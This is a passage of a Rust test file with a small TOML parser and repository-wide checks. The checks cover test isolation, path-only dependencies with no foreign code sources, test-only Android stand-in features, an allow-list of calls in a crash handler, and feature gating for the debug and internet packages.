        let open = (list..tokens.len()).find(|&i| tokens[i].is("=")).unwrap() + 1;
        let list = &tokens[open + 1..group_end(&tokens, open).unwrap() - 1];
        list.iter().filter(|t| !t.is(",")).map(|t| t.text.trim_matches('"')).collect()
    });
    assert!(alone.is_disjoint(&long), "what runs alone is not beside others");

    let ledger = read(&root, "tests/e2e/LEDGER.txt");
    let tests: BTreeSet<&str> = ledger.lines().filter_map(|line| Some(line.split_once(" @ ")?.0)).collect();
    for name in &alone {
        let a_test = tests.contains(name) || tests.iter().any(|test| test.split_once("::").is_some_and(|(file, _)| file == *name));
        assert!(a_test, "{name} is to run alone, and there are no such tests");
    }
    for name in &long {
        assert!(tests.contains(name), "{name} takes long, and there is no such test");
    }

    // `live 2` in the script of a window: two seconds of them. All other steps go by numbers of pictures.
    let seconds = |step: &str| step.strip_prefix("live ").is_some_and(|time| time.starts_with(|c: char| c == '{' || c.is_ascii_digit()));
    let lives = |token: &Token| token.text.trim_start_matches('"').split("\\n").any(seconds);
    let mut times = [0, 0];
    for file in files(&root, &|f| f.ends_with(".rs") && (f.starts_with("tests/") || f.contains("/tests/"))) {
        let text = read(&root, &file);
        let tokens = lex(&text).unwrap();
        for (ask, token) in tokens.iter().enumerate() {
            let window = lives(token);
            if !window && !asks.iter().any(|word| token.is(word)) {
                continue;
            }
            let function = (1..ask).rev().find(|&i| tokens[i - 1].is("fn") && !tokens[i].is("(")).map_or("", |i| tokens[i].text);
            let test = format!("{file}::{function}");
            assert!(alone.contains(&*file) || alone.contains(&*test), "{test} measures time, and is not in `ALONE` in xtask/src/beside.rs");
            times[window as usize] += 1;
        }
    }
    assert!(times[0] >= 14 && times[1] >= 6, "nobody measures time any more, or no window goes by the clock: {times:?}");
}

/// Cargo puts a program in its place anew every time it is told to run it. A Mac checks the file of a program that
/// begins, and ends the program without a word if the file is gone at that moment. Test files run beside each other,
/// and so none of them has cargo run the developer tool if whoever runs the tests is that program and says where it is.
#[test]
fn e2e_no_two_tests_have_cargo_run_the_same_program() {
    let (root, mut found) = (root(), 0);
    for file in files(&root, &|f| f.ends_with(".rs") && (f.starts_with("tests/") || f.contains("/tests/"))) {
        let text = read(&root, &file);
        let count = |name: &str| lex(&text).unwrap().iter().filter(|t| t.text == name).count();
        let (starts, asks) = (count("\"cargo\""), count("\"ATLAS_XTASK\""));
        assert_eq!(starts, asks, "{file} starts cargo without asking for `ATLAS_XTASK` first");
        found += starts;
    }
    assert!(found > 0, "nobody starts cargo any more");
}

/// Two test files that run at the same time must not write the same file. Each has folders or pictures of its own in
/// the build output, and so have the tests beside the code of a part. What it puts where every program of the machine may
/// put something has the number of its process in its name.
#[test]
fn e2e_no_two_test_files_write_to_the_same_place() {
    let root = root();
    let mut places: BTreeMap<(&str, String), String> = BTreeMap::new();
    let mut numbered = 0;
    let is_test = |file: &str| file.starts_with("tests/") || file.contains("/tests/");
    for file in files(&root, &|f| f.ends_with(".rs") && (is_test(f) || f.contains("/src/"))) {
        let text = read(&root, &file);
        let tokens = lex(&text).unwrap();
        for i in 1..tokens.len().saturating_sub(2) {
            let kind = match tokens[i].text {
                _ if !tokens[i + 1].is("(") || tokens[i - 1].is("fn") => continue,
                "artefacts" => "a folder",
                _ if !is_test(&file) => continue,
                "save" => "a picture",
                "temp_dir" => "a folder for everybody",
                _ => continue,
            };
            let named = &tokens[i + 2];
            if named.text.starts_with('"') {
                let other = places.insert((kind, named.text.to_string()), file.clone());
                assert!(other.as_ref().is_none_or(|other| *other == file), "{file} and {other:?} both write to {}", named.text);
            } else {
                let rest = tokens[i..].iter().take_while(|token| !token.is(";"));
                assert!(rest.clone().any(|token| token.is("id")), "{file} writes to {kind} without a name of its own");
                numbered += 1;
            }
        }
    }
    assert!(places.len() >= 14 && numbered >= 4, "{places:?} and {numbered} more");
    assert_ne!(place("window", true), place("window", false), "what ships is tried at the same time");
}

// ---------------------------------------------------------------- rule 1 --

/// A value of the TOML that Cargo.toml files are written in.
#[derive(Clone, Debug, PartialEq)]
enum Toml {
    String(String),
    /// Numbers, booleans and dates, as written.
    Bare(String),
    Array(Vec<Toml>),
    Table(Table),
}

type Table = BTreeMap<String, Toml>;

/// Parses a manifest. Multi-line strings are the one TOML form it refuses.
fn parse_toml(text: &str) -> Result<Table, String> {
    let mut p = TomlParser { rest: text };
    let mut top = Table::new();
    let mut section: Vec<String> = Vec::new();
    loop {
        p.space(true);
        if p.rest.is_empty() {
            return Ok(top);
        }
        if p.eat("[") {
            let array = p.eat("[");
            section = p.key()?;
            p.expect(if array { "]]" } else { "]" })?;
            if array {
                let (last, path) = section.split_last().ok_or("empty header")?;
                match table_at(&mut top, path)?.entry(last.clone()).or_insert_with(|| Toml::Array(Vec::new())) {
                    Toml::Array(items) => items.push(Toml::Table(Table::new())),
                    _ => return Err(format!("[[{}]] is not an array", section.join("."))),
                }
            } else {
                table_at(&mut top, &section)?;
            }
        } else {
            let key = p.key()?;
            p.expect("=")?;
            let value = p.value()?;
            let (last, path) = key.split_last().ok_or("empty key")?;
            let table = table_at(table_at(&mut top, &section)?, path)?;
            if table.insert(last.clone(), value).is_some() {
                return Err(format!("{} is defined twice", key.join(".")));
            }
        }
        p.space(false);
        if !p.rest.is_empty() && !p.rest.starts_with('\n') {
            return Err(format!("unexpected text: {}", p.rest.lines().next().unwrap_or_default()));
        }
    }
}

/// The table at `path`, made if missing; in an array of tables, its last one.
fn table_at<'t>(table: &'t mut Table, path: &[String]) -> Result<&'t mut Table, String> {
    let Some((first, rest)) = path.split_first() else { return Ok(table) };
    match table.entry(first.clone()).or_insert_with(|| Toml::Table(Table::new())) {
        Toml::Table(t) => table_at(t, rest),
        Toml::Array(items) => match items.last_mut() {
            Some(Toml::Table(t)) => table_at(t, rest),
            _ => Err(format!("{first} is not a table")),
        },
        _ => Err(format!("{first} is not a table")),
    }
}

struct TomlParser<'a> {
    rest: &'a str,
}

impl TomlParser<'_> {
    /// Skips blanks and comments, and line ends if asked to.
    fn space(&mut self, lines: bool) {
        loop {
            self.rest = self.rest.trim_start_matches(|c| matches!(c, ' ' | '\t' | '\r') || (lines && c == '\n'));
            if !self.rest.starts_with('#') {
                return;
            }
            self.rest = &self.rest[self.rest.find('\n').unwrap_or(self.rest.len())..];
        }
    }
    fn eat(&mut self, token: &str) -> bool {
        self.space(false);
        let rest = self.rest.strip_prefix(token);
        self.rest = rest.unwrap_or(self.rest);
        rest.is_some()
    }
    fn expect(&mut self, token: &str) -> Result<(), String> {
        if self.eat(token) { Ok(()) } else { Err(format!("expected `{token}` before: {}", self.rest.lines().next().unwrap_or_default())) }
    }

    /// `a`, `"a"` or `'a'`, joined by dots.
    fn key(&mut self) -> Result<Vec<String>, String> {
        let mut out = Vec::new();
        loop {
            self.space(false);
            if self.rest.starts_with(['"', '\'']) {
                out.push(self.string()?);
            } else {
                let bare = |c: char| c.is_ascii_alphanumeric() || c == '_' || c == '-';
                let len = self.rest.find(|c| !bare(c)).unwrap_or(self.rest.len());
                if len == 0 {
                    return Err(format!("expected a key before: {}", self.rest.lines().next().unwrap_or_default()));
                }
                out.push(self.rest[..len].to_string());
                self.rest = &self.rest[len..];
            }
            if !self.eat(".") {
                return Ok(out);
            }
        }
    }

    fn string(&mut self) -> Result<String, String> {
        let quote = &self.rest[..1];
        if self.rest.starts_with(&quote.repeat(3)) {
            return Err("multi-line strings are not supported here".into());
        }
        let mut out = String::new();
        let mut chars = self.rest.char_indices().skip(1);
        while let Some((i, c)) = chars.next() {
            match c {
                '\n' => break,
                '\\' if quote == "\"" => match chars.next().map(|(_, c)| c) {
                    Some(c @ ('"' | '\\')) => out.push(c),
                    Some(c @ ('n' | 't' | 'r')) => out.push(if c == 'n' {
                        '\n'
                    } else if c == 't' {
                        '\t'
                    } else {
                        '\r'
                    }),
                    _ => return Err("unsupported escape in a string".into()),
                },
                c if quote.starts_with(c) => {
                    self.rest = &self.rest[i + 1..];
                    return Ok(out);
                }
                c => out.push(c),
            }
        }
        Err("unterminated string".into())
    }

    fn value(&mut self) -> Result<Toml, String> {
        self.space(false);
        if self.rest.starts_with(['"', '\'']) {
            return self.string().map(Toml::String);
        }
        if self.eat("[") {
            let mut items = Vec::new();
            loop {
                self.space(true);
                if self.eat("]") {
                    return Ok(Toml::Array(items));
                }
                items.push(self.value()?);
                self.space(true);
                if !self.eat(",") {
                    self.expect("]")?;
                    return Ok(Toml::Array(items));
                }
            }
        }
        if self.eat("{") {
            let mut table = Table::new();
            loop {
                self.space(true);
                if self.eat("}") {
                    return Ok(Toml::Table(table));
                }
                let key = self.key()?;
                self.expect("=")?;
                let value = self.value()?;
                let (last, path) = key.split_last().ok_or("empty key")?;
                if table_at(&mut table, path)?.insert(last.clone(), value).is_some() {
                    return Err(format!("{} is defined twice", key.join(".")));
                }
                self.space(true);
                if !self.eat(",") {
                    self.expect("}")?;
                    return Ok(Toml::Table(table));
                }
            }
        }
        let len = self.rest.find([',', ']', '}', '#', '\n', ' ', '\t', '\r']).unwrap_or(self.rest.len());
        if len == 0 {
            return Err(format!("expected a value before: {}", self.rest.lines().next().unwrap_or_default()));
        }
        let bare = self.rest[..len].to_string();
        self.rest = &self.rest[len..];
        Ok(Toml::Bare(bare))
    }
}

/// Every dependency a manifest declares: section, name, value. Cargo also
/// reads the section names with an underscore.
fn dependencies(manifest: &Table) -> Vec<(String, &str, &Toml)> {
    const SECTIONS: [&str; 5] = ["dependencies", "dev-dependencies", "dev_dependencies", "build-dependencies", "build_dependencies"];
    fn table<'a>(holder: &'a Table, key: &str) -> Option<&'a Table> {
        if let Some(Toml::Table(t)) = holder.get(key) { Some(t) } else { None }
    }
    let mut holders = vec![(String::new(), manifest)];
    holders.extend(table(manifest, "workspace").map(|w| ("workspace.".to_string(), w)));
    if let Some(targets) = table(manifest, "target") {
        holders.extend(targets.keys().filter_map(|name| Some((format!("target.{name}."), table(targets, name)?))));
    }
    let mut out = Vec::new();
    for (prefix, holder) in holders {
        for section in SECTIONS {
            for (name, value) in table(holder, section).into_iter().flatten() {
                out.push((format!("{prefix}{section}"), name.as_str(), value));
            }
        }
    }
    out
}

/// What is wrong with a manifest's dependencies. `workspace` is the root
/// manifest, `is_package` tells whether a path (as written in this manifest)
/// is a package of this repository.
fn manifest_problems(text: &str, workspace: &Table, is_package: &dyn Fn(&str) -> bool) -> Result<Vec<String>, String> {
    const KEYS: [&str; 7] = ["path", "workspace", "features", "default-features", "default_features", "optional", "package"];
    let manifest = parse_toml(text)?;
    let mut out = Vec::new();
    for forbidden in ["patch", "replace"] {
        if manifest.contains_key(forbidden) {
            out.push(format!("a [{forbidden}] section can put foreign code in place of a path dependency"));
        }
    }
    let shared = dependencies(workspace);
    for (section, name, value) in dependencies(&manifest) {
        let mut problem = |why: String| out.push(format!("[{section}] {name}: {why}"));
        let Toml::Table(entry) = value else {
            problem("a bare version comes from a registry".into());
            continue;
        };
        for key in entry.keys().filter(|k| !KEYS.contains(&k.as_str())) {
            problem(format!("`{key}` has no place in a path dependency"));
        }
        match (entry.get("path"), entry.get("workspace")) {
            (Some(Toml::String(path)), None) if is_package(path) => {}
            (Some(Toml::String(path)), None) => problem(format!("`{path}` is not a package of this repository")),
            (None, Some(Toml::Bare(yes))) if yes == "true" => {
                // The definition itself is checked with the root manifest.
                let defined = shared.iter().find(|(s, n, _)| s == "workspace.dependencies" && *n == name);
                if !defined.is_some_and(|(_, _, v)| matches!(v, Toml::Table(t) if t.contains_key("path"))) {
                    problem("the workspace does not define it as a path dependency".into());
                }
            }
            _ => problem("neither a path nor `workspace = true`".into()),
        }
    }
    Ok(out)
}

#[test]
fn e2e_every_manifest_entry_is_a_path_dependency() {
    let root = root();
    let all = files(&root, &|_| true);
    let packages = package_dirs(&root, &all);
    let workspace = parse_toml(&read(&root, "Cargo.toml")).expect("root manifest");
    let (mut problems, mut manifests, mut entries) = (Vec::new(), 0, 0);
    for file in all.iter().filter(|f| *f == "Cargo.toml" || f.ends_with("/Cargo.toml")) {
        let dir = root.join(parent(file));
        // Only a directory whose own manifest this loop reads will do.
        let is_package = |path: &str| {
            let real = dir.join(path).canonicalize();
            let inside = real.as_deref().ok().and_then(|p| p.strip_prefix(&root).ok()).map(|p| p.to_string_lossy().replace('\\', "/"));
            Path::new(path).is_relative() && inside.is_some_and(|p| packages.contains(&p))
        };
        let text = read(&root, file);
        let found = manifest_problems(&text, &workspace, &is_package).unwrap_or_else(|e| panic!("{file}: {e}"));
        problems.extend(found.into_iter().map(|p| format!("{file}: {p}")));
        manifests += 1;
        entries += dependencies(&parse_toml(&text).expect("parsed above")).len();
    }
    assert!(manifests >= 13 && entries >= 40, "manifest discovery is broken: {entries} dependencies in {manifests} manifests");

    // Cargo's own settings can redirect dependencies as well, link a library or start a program. There are none: not where a
    // package is, nor above.
    let settings = |is_there: &dyn Fn(&str) -> bool| -> BTreeSet<String> {
        let above = |package| std::iter::successors(Some(package), |dir: &&str| (!dir.is_empty()).then(|| parent(dir)));
        let files =
            packages.iter().flat_map(|p| above(p.as_str())).flat_map(|dir| ["", ".toml"].map(|end| format!("{dir}/.cargo/config{end}")));
        files.map(|file| file.trim_start_matches('/').to_string()).filter(|file| is_there(file)).collect()
    };
    let example = ["crates/atlas_app/.cargo/config", "crates/.cargo/config.toml", ".cargo/config", "crates/atlas_app/src/.cargo/config"];
    assert_eq!(settings(&|file| example.contains(&file)).len(), 3);
    problems.extend(settings(&|file| root.join(file).exists()).iter().map(|file| format!("{file}: may bring in foreign code")));
    for file in all.iter().filter(|f| f.ends_with("Cargo.lock")) {
        for line in read(&root, file).lines().filter(|l| l.trim_start().starts_with("source")) {
            problems.push(format!("{file}: a package from outside: {line}"));
        }
    }
    assert!(problems.is_empty(), "CLAUDE.md rule 1:\n  {}", problems.join("\n  "));
}

/// With `stand-in` the Android side of `atlas_window` runs on any machine, and Android's functions
/// are played by functions of the tests. Nothing that ships may have that in it.
#[test]
fn e2e_the_stand_in_for_android_is_in_test_builds_only() {
    /// What switches it on, but for tests and the features that only hand it on under this name.
    fn switches(manifest: &Table) -> Vec<String> {
        let asks = |names: &Toml| matches!(names, Toml::Array(all) if format!("{all:?}").contains("stand-in"));
        let dependencies = dependencies(manifest).into_iter().filter(|(section, _, value)| {
            !section.contains("dev") && matches!(value, Toml::Table(entry) if entry.get("features").is_some_and(asks))
        });
        let mut out: Vec<String> = dependencies.map(|(section, name, _)| format!("[{section}] {name}")).collect();
        if let Some(Toml::Table(features)) = manifest.get("features") {
            out.extend(features.iter().filter(|(name, on)| *name != "stand-in" && asks(on)).map(|(name, _)| format!("[features] {name}")));
        }
        out
    }
    // The check itself first.
    let found = |text: &str| switches(&parse_toml(text).unwrap());
    assert_eq!(found("[dependencies]\na = { path = \"a\", features = [\"stand-in\"] }"), ["[dependencies] a"]);
    assert_eq!(
        found("[target.'cfg(unix)'.dependencies.a]\npath = \"a\"\nfeatures = [\"stand-in\"]"),
        ["[target.cfg(unix).dependencies] a"]
    );
    assert_eq!(found("[features]\ndefault = [\"b\", \"stand-in\"]\nb = [\"a/stand-in\"]"), ["[features] b", "[features] default"]);
    assert_eq!(
        found("[features]\nstand-in = [\"a/stand-in\"]\n[dev-dependencies]\na = { path = \"a\", features = [\"stand-in\"] }"),
        [""; 0]
    );

    let root = root();
    let mut offers = 0;
    for file in files(&root, &|f| f.ends_with("Cargo.toml")) {
        let manifest = parse_toml(&read(&root, &file)).unwrap_or_else(|e| panic!("{file}: {e}"));
        assert_eq!(switches(&manifest), [""; 0], "{file}");
        offers += usize::from(matches!(manifest.get("features"), Some(Toml::Table(features)) if features.contains_key("stand-in")));
    }
    assert!(offers >= 1, "it has another name by now, and nobody looks for that");
}

/// All that the debug package calls on a thread that has crashed: what stands in this file from `on_crash` on. That thread
/// may have been in the middle of asking for memory, and another one in the middle of writing a line. If somebody asks for a
/// lock then, or for memory, he may wait for ever, and nobody hears of the crash. So all is here by name, and whoever adds a
/// name has looked at what it does. (That it takes no memory is measured too, in `debug_crash.rs`.)
const ON_A_CRASH: &str = "crates/atlas_window/src/android/debug/crash.rs";
#[rustfmt::skip]
const CALLED_THERE: &[&str] = &[
    // What stands there itself, and where all is that was made ready before.
    "address", "copy_lines_of", "decimal", "digits", "kept", "library", "number", "on_crash", "say", "time",
    "without_signature",
    // The system: at most a call of its kernel each. (`add` is a `write`, and `read_at` a `pread`.)
    "add", "getpid", "gettid", "nanosleep", "read_at", "sigaction", "syscall", "unix_time",
    // Numbers, bytes that are there, and places in memory.
    "AcqRel", "Acquire", "Ok", "Release", "Some", "any", "cast", "contains", "copy_within", "div_euclid", "enumerate", "find",
    "from", "get", "get_mut", "into", "iter", "len", "load", "min", "null_mut", "position", "read", "rem_euclid", "store", "swap",
    "unsigned_abs", "unwrap_or_default", "zip",
];

/// What of that is ours and stands in another file, each with all that it calls itself. A lock could be behind one of these names, too.
#[rustfmt::skip]
const ALSO_CALLED_THERE: [(&str, &str, &[&str]); 12] = [
    ("crates/atlas_window/src/android/debug/kept.rs", "kept", &["Acquire", "as_ref", "load"]),
    ("crates/atlas_window/src/ndk/debug.rs", "library", &[]),
    ("crates/atlas_window/src/ndk/debug.rs", "read", &["add", "cast", "read"]),
    ("crates/atlas_window/src/ndk/debug.rs", "without_signature", &["arch", "asm!", "cfg", "inout", "not", "options"]),
    ("crates/atlas_sys/src/file.rs", "add", &["write_all"]),
    ("crates/atlas_sys/src/file.rs", "write_all", &[
        "EIO", "Err", "Ok", "System", "as_ptr", "cast", "is_empty", "len", "min", "undisturbed", "write",
    ]),
    ("crates/atlas_sys/src/file.rs", "read_at", &[
        "EINVAL", "Offset", "Ok", "System", "and_then", "as_mut_ptr", "cast", "checked_add", "len", "min", "ok", "ok_or", "pread",
        "try_from", "undisturbed",
    ]),
    ("crates/atlas_sys/src/file.rs", "undisturbed", &["EINTR", "Err", "Ok", "ask", "last", "last_error", "try_from"]),
    ("crates/atlas_sys/src/file.rs", "last", &["System", "last_error"]),
    ("crates/atlas_sys/src/c.rs", "last_error", &["errno"]),
    ("crates/atlas_sys/src/time.rs", "unix_time", &["CLOCK_REALTIME", "read"]),
    ("crates/atlas_sys/src/time.rs", "read", &["Moment", "clock_gettime"]),
];

/// See above.
#[test]
fn e2e_what_runs_after_a_crash_asks_for_nothing_that_may_be_taken() {
    /// Whatever is called, or named with a path, and macros.
    fn names(tokens: &[Token]) -> BTreeSet<String> {
        const WORDS: [&str; 8] = ["for", "fn", "if", "in", "let", "match", "return", "while"];
        let mut out = BTreeSet::new();
        for i in 0..tokens.len() {
            let is = |at: usize, what: &str| tokens.get(at).is_some_and(|t| t.is(what));
            let name = name_of(tokens.get(i));
            if name.is_empty() || WORDS.contains(&name) || (i > 0 && is(i - 1, "fn")) {
                continue;
            }
            if is(i + 1, "!") && !is(i + 2, "=") {
                out.insert(format!("{name}!"));
            } else if is(i + 1, "(") || (is(i + 1, ":") && is(i + 2, ":") && is(i + 3, "<")) || (i > 1 && is(i - 1, ":") && is(i - 2, ":"))
            {
                out.insert(name.to_string());
            }
        }
        out
    }
    /// What stands in the braces of the one function with this name.
    fn body<'a, 'b>(tokens: &'a [Token<'b>], function: &str) -> &'a [Token<'b>] {
        let all: Vec<usize> = (1..tokens.len()).filter(|&i| tokens[i - 1].is("fn") && tokens[i].is(function)).collect();
        let [begin] = all[..] else { panic!("{function}: there are {} of that name", all.len()) };
        let open = (begin..tokens.len()).find(|&i| tokens[i].is("{")).expect("a body");
        let mut deep = 0;
        let end = (open..tokens.len()).find(|&i| {
            deep += i32::from(tokens[i].is("{")) - i32::from(tokens[i].is("}"));
            deep == 0
        });
        &tokens[open..end.expect("an end")]
    }
    // The check itself first.
    let found = |text: &str| names(&lex(text).unwrap()).into_iter().collect::<Vec<_>>();
    assert_eq!(found("fn a(b: u8) -> u8 { if (b != 1) { c(b) } else { d.lock().e } }"), ["c", "lock"]);
    let one = lex("fn a(b: B) { c() } fn d() -> E { if f { g() } h() } fn i() { j() }").unwrap();
    assert_eq!(names(body(&one, "d")).into_iter().collect::<Vec<_>>(), ["g", "h"]);
    assert_eq!(found("fn a() { b::<u8>(); c.map(String::from); vec![1]; let (d, e) = (1, 2); }"), ["b", "from", "map", "vec!"]);

    let text = read(&root(), ON_A_CRASH);
    let tokens = lex(&text).unwrap();
    let begin = (1..tokens.len()).find(|&i| tokens[i - 1].is("fn") && tokens[i].is("on_crash")).expect("it has another name by now");
    assert_eq!(names(&tokens[begin..]), CALLED_THERE.iter().map(|name| name.to_string()).collect());
    for (file, function, calls) in ALSO_CALLED_THERE {
        let text = read(&root(), file);
        assert_eq!(names(body(&lex(&text).unwrap(), function)), calls.iter().map(|name| name.to_string()).collect(), "{file}: {function}");
    }
}

/// What only the debug package for phones has (docs/parts/debug.md) is behind the feature `debug`, what only the packages with internet have
/// (docs/parts/internet.md) behind `internet`, and what both have behind `panel`. Who wants it has to name it to cargo: no package asks another
/// one for it, not even for its tests, for cargo unites the features of all that it builds in one. These features alone hand it on, and
/// neither of the first two the other. Its tests are in files whose names begin with `debug` or `internet`, or with `both` for what is only
/// there with both. Each of them cargo leaves out without the features, and xtask knows every package that has some, and what else they need:
/// without that cargo leaves them out as well, and says nothing.
#[test]
fn e2e_what_only_the_debug_package_has_is_asked_for_by_name() {
    const NAMES: [&str; 3] = ["debug", "internet", "panel"];
    /// Which of these is in a list of features, of this package or of another one.
    fn asked(list: Option<&Toml>) -> BTreeSet<&'static str> {
        let Some(Toml::Array(all)) = list else { return BTreeSet::new() };
        let is_one = |name: &Toml, of: &str| matches!(name, Toml::String(name) if name.rsplit('/').next().unwrap() == of);
        NAMES.into_iter().filter(|of| all.iter().any(|name| is_one(name, of))).collect()
    }
    /// Whether a feature with this name may switch that one on.
    fn hands_on(name: &str, on: &str) -> bool {
        NAMES.contains(&name) && (on == name || on == "panel")
    }
    /// What switches it on.
    fn switches(manifest: &Table) -> Vec<String> {
        let dependencies = dependencies(manifest).into_iter();
        let dependencies =
            dependencies.filter(|(_, _, value)| matches!(value, Toml::Table(entry) if !asked(entry.get("features")).is_empty()));
        let mut out: Vec<String> = dependencies.map(|(section, name, _)| format!("[{section}] {name}")).collect();
        if let Some(Toml::Table(features)) = manifest.get("features") {
            let others = features.iter().filter(|(name, on)| asked(Some(on)).iter().any(|on| !hands_on(name, on)));
            out.extend(others.map(|(name, _)| format!("[features] {name}")));
        }
        out
    }
    /// The test files that are left out without some of it, and without which.
    fn left_out(manifest: &Table) -> BTreeMap<String, BTreeSet<&'static str>> {
        let Some(Toml::Array(tests)) = manifest.get("test") else { return BTreeMap::new() };
        let tables = tests.iter().filter_map(|test| if let Toml::Table(test) = test { Some(test) } else { None });
        let named = tables.map(|test| {
            let name = if let Some(Toml::String(name)) = test.get("name") { name.clone() } else { "?".into() };
            (name, asked(test.get("required-features")))
        });
        named.filter(|(_, without)| !without.is_empty()).collect()
    }
    /// What else the test files need that are left out without this one.
    fn besides(manifest: &Table, feature: &str) -> BTreeSet<String> {
        let Some(Toml::Array(tests)) = manifest.get("test") else { return BTreeSet::new() };
        let needs = tests.iter().filter_map(|test| if let Toml::Table(test) = test { test.get("required-features") } else { None });
        let lists = needs.filter(|list| asked(Some(list)).contains(feature)).filter_map(|list| match list {
            Toml::Array(all) => Some(all),
            _ => None,
        });
        let names = lists.flatten().filter_map(|name| if let Toml::String(name) = name { Some(name.clone()) } else { None });
        names.filter(|name| !NAMES.contains(&name.as_str())).collect()
    }
    /// Without which a test file has to be left out that has this name.
    fn by_name(name: &str) -> BTreeSet<&'static str> {
        let begins = |with: &str| name.starts_with(with);
        BTreeSet::from_iter(match () {
            _ if begins("both") => vec!["debug", "internet"],
            _ if begins("internet") => vec!["internet"],
            _ if begins("debug") => vec!["debug"],
            _ => vec![],
        })
    }
    // The check itself first.
    let found = |text: &str| switches(&parse_toml(text).unwrap());
    assert_eq!(found("[dependencies]\na = { path = \"a\", features = [\"b\", \"debug\"] }"), ["[dependencies] a"]);
    assert_eq!(found("[dependencies]\na = { path = \"a\", features = [\"internet\"] }"), ["[dependencies] a"]);
    assert_eq!(found("[dev-dependencies.a]\nworkspace = true\nfeatures = [\"panel\"]"), ["[dev-dependencies] a"]);
    assert_eq!(found("[features]\ndefault = [\"debug\"]\nb = [\"a?/panel\"]"), ["[features] b", "[features] default"]);
    assert_eq!(found("[features]\ndefault = [\"b\"]\nb = [\"debugger\"]\ndebug = [\"a/debug\", \"panel\"]\npanel = []"), [""; 0]);
    assert_eq!(found("[features]\ndefault = [\"a/internet\"]\ninternet = [\"a/internet\", \"panel\"]"), ["[features] default"]);
    let crossed = "[features]\ndebug = [\"internet\"]\ninternet = [\"a/debug\"]\npanel = [\"internet\"]";
    assert_eq!(found(crossed), ["[features] debug", "[features] internet", "[features] panel"]);
    let two = "[[test]]\nname = \"debug_a\"\nrequired-features = [\"debug\"]\n[[test]]\nname = \"b\"\nrequired-features = [\"c\"]";
    assert_eq!(left_out(&parse_toml(two).unwrap()), BTreeMap::from([("debug_a".to_string(), by_name("debug_a"))]));
    let both = "[[test]]\nname = \"both_a\"\nrequired-features = [\"internet\", \"debug\"]";
    assert_eq!(left_out(&parse_toml(both).unwrap()), BTreeMap::from([("both_a".to_string(), by_name("both_a"))]));
    let more = "[[test]]\nname = \"debug_a\"\nrequired-features = [\"debug\", \"c\"]\n[[test]]\nname = \"b\"\nrequired-features = [\"d\"]";
    let more = ["debug", "internet"].map(|feature| besides(&parse_toml(more).unwrap(), feature));
    assert_eq!(more, [BTreeSet::from(["c".to_string()]), BTreeSet::new()]);

    let root = root();
    let all = files(&root, &|_| true);
    let mut offer: BTreeMap<&str, BTreeSet<String>> = BTreeMap::new();
    let (mut tested, mut needed) = (offer.clone(), offer.clone());
    for file in all.iter().filter(|f| f.ends_with("Cargo.toml")) {
        let manifest = parse_toml(&read(&root, file)).unwrap_or_else(|e| panic!("{file}: {e}"));
        assert_eq!(switches(&manifest), [""; 0], "{file}");
        let folder = format!("{}/tests/", parent(file));
        let there = all.iter().filter_map(|f| f.strip_prefix(&folder)?.strip_suffix(".rs")).filter(|name| !by_name(name).is_empty());
        let there: BTreeMap<String, BTreeSet<&str>> = there.map(|name| (name.to_string(), by_name(name))).collect();
        assert_eq!(
            left_out(&manifest),
            there,
            "{file}: test files left out without a feature, and those called `debug...`, `internet...` and `both...`"
        );
        let name = parent(file).rsplit('/').next().unwrap().to_string();
        for feature in there.values().flatten() {
            tested.entry(feature).or_default().insert(name.clone());
        }
        if let Some(Toml::Table(features)) = manifest.get("features") {
            for feature in ["debug", "internet"].into_iter().filter(|feature| features.contains_key(*feature)) {
                offer.entry(feature).or_default().insert(name.clone());
                let all = besides(&manifest, feature).into_iter().chain([feature.to_string()]);
                needed.entry(feature).or_default().extend(all.map(|feature| format!("{name}/{feature}")));
            }
        }
    }
    let runner = read(&root, "xtask/src/main.rs");
    let tokens = lex(&runner).unwrap();
    for files in ["\"debug*\"", "\"internet*\"", "\"both*\""] {
        assert!(tokens.iter().any(|t| t.text == files), "xtask runs no test files called {files}");
    }
    for (feature, list) in [("debug", "DEBUG"), ("internet", "INTERNET")] {
        let (offer, tested) = (&offer[feature], &tested[feature]);
        let list = (1..tokens.len()).find(|&i| tokens[i - 1].is("const") && tokens[i].is(list)).expect("xtask has this list");
        let open = (list..tokens.len()).find(|&i| tokens[i].is("=")).unwrap() + 1;
        let words: Vec<&str> = tokens[open + 1..group_end(&tokens, open).unwrap() - 1].iter().map(|t| t.text.trim_matches('"')).collect();
        let words: Vec<&str> = words.into_iter().filter(|word| *word != ",").collect();
        let known: BTreeSet<String> = words.windows(2).filter(|two| two[0] == "-p").map(|two| two[1].to_string()).collect();
        assert_eq!(&known, offer, "the packages with a feature `{feature}`, and those that xtask knows");
        let features: BTreeSet<String> = words.last().unwrap().split(',').map(str::to_string).collect();
        assert_eq!(features, needed[feature], "what the tests of `{feature}` need, and what xtask builds them with");
        assert!(!tested.is_empty() && tested.is_subset(offer), "{tested:?} have tests of `{feature}`, and {offer:?} have it");
    }
}

/// Cargo puts the programs of every build into one folder, and `xtask ci` builds all tests, those with a feature and those without, before it
/// runs any of them. So what a test with a feature starts may be there with that feature only. Else it starts what the last build has left
/// there, which may be the one without.
#[test]
fn e2e_a_test_with_a_feature_starts_no_program_that_every_build_makes() {
    /// The programs that this file with tests may not start: they are there without something that the file needs.
    fn wrong(manifest: &Table, test: &str, text: &str) -> Vec<String> {
        let needs = |kind: &str, name: &str| -> BTreeSet<String> {
            let Some(Toml::Array(all)) = manifest.get(kind) else { return BTreeSet::new() };
            let tables = all.iter().filter_map(|one| if let Toml::Table(one) = one { Some(one) } else { None });
            let this = tables.filter(|one| matches!(one.get("name"), Some(Toml::String(is)) if is == name));
            let lists = this.filter_map(|one| if let Some(Toml::Array(list)) = one.get("required-features") { Some(list) } else { None });
            lists.flatten().filter_map(|name| if let Toml::String(name) = name { Some(name.clone()) } else { None }).collect()
        };
        let tokens = lex(text).unwrap();
        let started = tokens.iter().filter_map(|t| t.text.strip_prefix("\"CARGO_BIN_EXE_")?.strip_suffix('"'));
        started.filter(|name| !needs("test", test).is_subset(&needs("bin", name))).map(str::to_string).collect()
    }
    // The check itself first.
    let of = |kind: &str, name: &str, needs: &str| format!("[[{kind}]]\nname = \"{name}\"\nrequired-features = [{needs}]\n");
    let manifest = [of("bin", "b", "\"c\""), of("test", "t", "\"c\""), of("test", "u", "\"c\", \"d\"")].concat();
    let manifest = parse_toml(&manifest).unwrap();
    let text = "const A: &str = env!(\"CARGO_BIN_EXE_a\"); const B: &str = env!(\"CARGO_BIN_EXE_b\");";
    assert_eq!(wrong(&manifest, "t", text), ["a"]);
    assert_eq!(wrong(&manifest, "u", text), ["a", "b"]);
